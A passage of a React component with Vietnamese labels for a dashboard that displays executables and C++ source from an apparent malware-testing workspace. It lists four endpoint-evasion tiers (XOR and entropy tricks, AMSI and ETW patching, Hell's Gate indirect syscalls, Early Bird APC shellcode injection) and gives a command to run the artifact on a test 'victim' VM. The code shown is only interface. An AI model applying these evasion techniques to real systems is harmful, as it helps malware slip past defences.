                      <div className="p-2.5 rounded bg-zinc-50 dark:bg-zinc-900 border border-zinc-200/70 dark:border-zinc-800">
                        <span className="text-xs font-mono uppercase text-zinc-600 dark:text-zinc-400 block">Mục tiêu nạp</span>
                        <span className="font-mono text-xs font-bold text-zinc-950 dark:text-zinc-50 mt-0.5 block">
                          Windows 11 Target VM
                        </span>
                      </div>
                    </div>

                    {selectedArtifact.sha256 && (
                      <div className="mt-4 p-3 rounded-md bg-zinc-50 dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 flex flex-wrap items-center justify-between gap-3">
                        <div className="min-w-0 flex-1">
                          <span className="text-xs font-mono uppercase text-zinc-600 dark:text-zinc-400 block">
                            Mã băm toàn vẹn SHA-256 (Artifact Checksum)
                          </span>
                          <span className="font-mono text-xs text-zinc-900 dark:text-zinc-100 break-all block mt-0.5 select-all">
                            {selectedArtifact.sha256}
                          </span>
                        </div>
                        <button
                          type="button"
                          data-capture-hide="true"
                          onClick={() => copyToClipboard(selectedArtifact.sha256!)}
                          aria-label="Sao chép toàn bộ mã băm SHA256"
                          className="px-2.5 py-1 rounded bg-white dark:bg-zinc-800 hover:bg-zinc-100 dark:hover:bg-zinc-700 border border-zinc-200 dark:border-zinc-700 text-xs font-mono text-zinc-700 dark:text-zinc-200 transition-colors cursor-pointer shrink-0 flex items-center gap-1"
                        >
                          {copiedHash === selectedArtifact.sha256 ? (
                            <>
                              <Check size={12} className="text-emerald-600 dark:text-emerald-400" aria-hidden="true" />
                              <span>Đã sao chép</span>
                            </>
                          ) : (
                            <>
                              <Copy size={12} className="text-zinc-600 dark:text-zinc-400" aria-hidden="true" />
                              <span>Sao chép SHA256</span>
                            </>
                          )}
                        </button>
                      </div>
                    )}
                  </div>

                  <div className="bg-white dark:bg-[#111114] border border-zinc-200 dark:border-zinc-800 rounded-lg p-5 shadow-xs">
                    <h3 className="font-mono text-xs font-bold uppercase tracking-wider text-zinc-950 dark:text-zinc-50 mb-3 flex items-center gap-2">
                      <Terminal size={14} className="text-blue-700 dark:text-blue-400" aria-hidden="true" />
                      <span>Cấu hình 4 Tầng Chiến thuật Né tránh (Defensive Matrix)</span>
                    </h3>
                    <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
                      {[
                        { slot: 'SLOT 1', title: 'Tầng 1: Chữ ký tĩnh & Entropy', desc: 'RCDATA Resource Embedding, mã hóa XOR nhiều byte và giảm entropy PE header.' },
                        { slot: 'SLOT 2', title: 'Tầng 2: AMSI & ETW Patching', desc: 'Vô hiệu hóa bộ quét AMSI & theo dõi sự kiện ETW cục bộ trong vùng nhớ tiến trình.' },
                        { slot: 'SLOT 3', title: 'Tầng 3: Syscall & Unhooking', desc: 'Gọi Indirect Syscall (Hell’s Gate / Halo’s Gate) né tránh user-mode hooks tại ntdll.dll.' },
                        { slot: 'SLOT 4', title: 'Tầng 4: Payload Injection', desc: 'Thực thi shellcode tuân thủ W^X (RW → RX) qua Remote Thread / Early Bird APC.' },
                      ].map((item) => (
                        <div key={item.slot} className="p-3 rounded-md border border-zinc-200 dark:border-zinc-800 bg-zinc-50/70 dark:bg-zinc-900">
                          <div className="flex items-center justify-between text-xs font-mono">
                            <span className="font-semibold text-zinc-900 dark:text-zinc-100">{item.title}</span>
                            <span className="text-[11px] px-1.5 py-0.5 rounded bg-emerald-100 dark:bg-emerald-950/70 text-emerald-800 dark:text-emerald-300 font-bold">
                              {item.slot}
                            </span>
                          </div>
                          <p className="text-xs text-zinc-600 dark:text-zinc-400 mt-1">{item.desc}</p>
                        </div>
                      ))}
                    </div>
                  </div>

                  <div className="bg-white dark:bg-[#111114] border border-zinc-200 dark:border-zinc-800 rounded-lg p-5 shadow-xs">
                    <div className="flex flex-wrap items-center justify-between gap-2 mb-2">
                      <h3 className="font-mono text-xs font-bold uppercase tracking-wider text-zinc-950 dark:text-zinc-50 flex items-center gap-2">
                        <FileCheck size={14} className="text-zinc-600 dark:text-zinc-400" aria-hidden="true" />
                        <span>Lệnh kiểm thử trên máy ảo đích (Windows Victim VM)</span>
                      </h3>
                      <button
                        type="button"
                        onClick={() =>
                          handleCopyCommand(
                            `Start-Process -FilePath "C:\\AgentWorkspace\\bin\\${selectedArtifact.name}" -Wait`
                          )
                        }
                        aria-label="Sao chép lệnh PowerShell"
                        className="inline-flex items-center gap-1 text-xs text-blue-700 dark:text-blue-400 hover:text-blue-900 dark:hover:text-blue-300 font-medium cursor-pointer"
                      >
                        {copiedCmd ? <Check size={12} className="text-emerald-600 dark:text-emerald-400" aria-hidden="true" /> : <Copy size={12} aria-hidden="true" />}
                        <span>{copiedCmd ? 'Đã sao chép' : 'Sao chép lệnh PowerShell'}</span>
                      </button>
                    </div>
                    <pre className="p-3 rounded bg-zinc-950 text-zinc-100 border border-zinc-800 font-mono text-xs overflow-x-auto select-all">
                      <code>
                        # Chạy trực tiếp tệp thực thi trên máy ảo Windows 11 kiểm thử:{'\n'}
                        Start-Process -FilePath &quot;C:\AgentWorkspace\bin\{selectedArtifact.name}&quot; -Wait
                      </code>
                    </pre>
                  </div>
                </div>
              ) : (
                <div className={clsx('flex-1 flex flex-col min-h-0 bg-white dark:bg-[#111114]', isA4Mode ? 'overflow-visible' : 'overflow-hidden')}>
                  <div
                    data-capture-hide="true"
                    className="px-4 py-2 border-b border-zinc-200 dark:border-zinc-800 bg-white dark:bg-[#111114] flex flex-wrap items-center justify-between gap-3 shrink-0"
                  >
                    <div className="relative flex-1 min-w-[200px] max-w-sm">
                      <Search size={13} className="absolute left-2.5 top-1/2 -translate-y-1/2 text-zinc-600 dark:text-zinc-400" aria-hidden="true" />
                      <input
                        type="text"
                        value={codeSearch}
                        onChange={(e) => setCodeSearch(e.target.value)}
                        aria-label="Tìm từ khóa trong mã nguồn"
                        placeholder="Tìm trong mã nguồn (vd: SLOT_, run_stage, CHECKPOINT)..."
                        className="w-full pl-8 pr-2.5 py-1 bg-zinc-50 dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-700 rounded text-xs text-zinc-950 dark:text-zinc-50 placeholder:text-zinc-500 dark:placeholder:text-zinc-400 focus:border-blue-600 focus:bg-white dark:focus:bg-zinc-950 font-mono"
                      />
                    </div>

                    <div className="flex items-center gap-1.5 text-xs font-mono text-zinc-600 dark:text-zinc-400 shrink-0 select-none">
                      {codeSearch.trim() ? (
                        <span className="text-blue-700 dark:text-blue-400 font-medium">{matchingLineCount} dòng khớp</span>
                      ) : (
                        <div className="hidden sm:flex items-center gap-1">
                          {['SLOT', 'run_stage', 'CHECKPOINT', 'NTSTATUS'].map((token) => (
                            <button
                              key={token}
                              type="button"
                              onClick={() => setCodeSearch(token)}
                              className="px-2 py-0.5 rounded bg-zinc-100 dark:bg-zinc-800 hover:bg-zinc-200 dark:hover:bg-zinc-700 text-zinc-700 dark:text-zinc-300 text-[11px] cursor-pointer transition-colors"
                            >
                              {token}
                            </button>
                          ))}
                        </div>
                      )}
                    </div>
                  </div>

                  <div className={clsx('flex-1 bg-zinc-50/40 dark:bg-[#09090B] select-text', isA4Mode ? 'overflow-visible' : 'overflow-auto')}>
                    {isLoadingContent ? (
                      <div className="h-60 flex flex-col items-center justify-center gap-2 text-xs text-zinc-600 dark:text-zinc-400">
                        <Loader2 size={18} className="animate-spin text-blue-600 dark:text-blue-400" aria-hidden="true" />
                        <span>Đang tải nội dung tệp...</span>
                      </div>
                    ) : contentError ? (
                      <div className="m-4 p-4 rounded-md bg-red-50 dark:bg-red-950/50 border border-red-200 dark:border-red-800 text-xs text-red-800 dark:text-red-200 font-mono flex items-start gap-2">
                        <AlertCircle size={15} className="shrink-0 mt-0.5" aria-hidden="true" />
                        <div>
                          <span className="font-semibold block">Lỗi tải tệp:</span>
                          <span>{contentError}</span>
                        </div>
                      </div>
                    ) : (
                      <div className="py-2 font-mono text-xs leading-[1.6] text-zinc-900 dark:text-zinc-200">
                        {previewLines.map((line, i) => {
                          const query = codeSearch.trim().toLowerCase();
                          const isSearchMatch = Boolean(query && line.toLowerCase().includes(query));
                          const isSlotMarker =
                            /\/\/\s*===\s*SLOT|run_stage_[1-4]|LOG_CHECKPOINT|record_checkpoint/i.test(line);

                          return (
                            <div
                              key={i}
                              className={clsx(
                                'flex px-3 hover:bg-zinc-100/80 dark:hover:bg-zinc-800/60',
                                isSearchMatch
                                  ? 'bg-amber-100/75 dark:bg-amber-900/40'
                                  : isSlotMarker
                                  ? 'bg-blue-50/75 dark:bg-blue-950/45'
                                  : ''
                              )}
                            >
                              <span className="w-11 shrink-0 pr-3 text-right text-zinc-600 dark:text-zinc-400 select-none tabular-nums text-xs">
                                {i + 1}
                              </span>
                              <span
                                className={clsx(
                                  'whitespace-pre overflow-x-visible',
                                  isSlotMarker && 'text-blue-900 dark:text-blue-300 font-semibold'
                                )}
                              >
                                {line || ' '}
                              </span>
                            </div>
                          );
                        })}
                      </div>
                    )}
                  </div>
                </div>
              )}
            </>
          ) : (
            <div className="flex-1 flex flex-col items-center justify-center p-8 text-center text-zinc-600 dark:text-zinc-400">
              <HardDrive size={36} className="mb-3 text-zinc-400 dark:text-zinc-600" aria-hidden="true" />
              <h3 className="font-mono text-sm font-semibold text-zinc-800 dark:text-zinc-200">Chưa chọn hiện vật</h3>
              <p className="text-xs text-zinc-600 dark:text-zinc-400 max-w-sm mt-1">
                Chọn một tệp thực thi (.exe) hoặc mã nguồn C++ từ danh sách bên trái để kiểm tra chi tiết cấu trúc và nội dung.
              </p>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
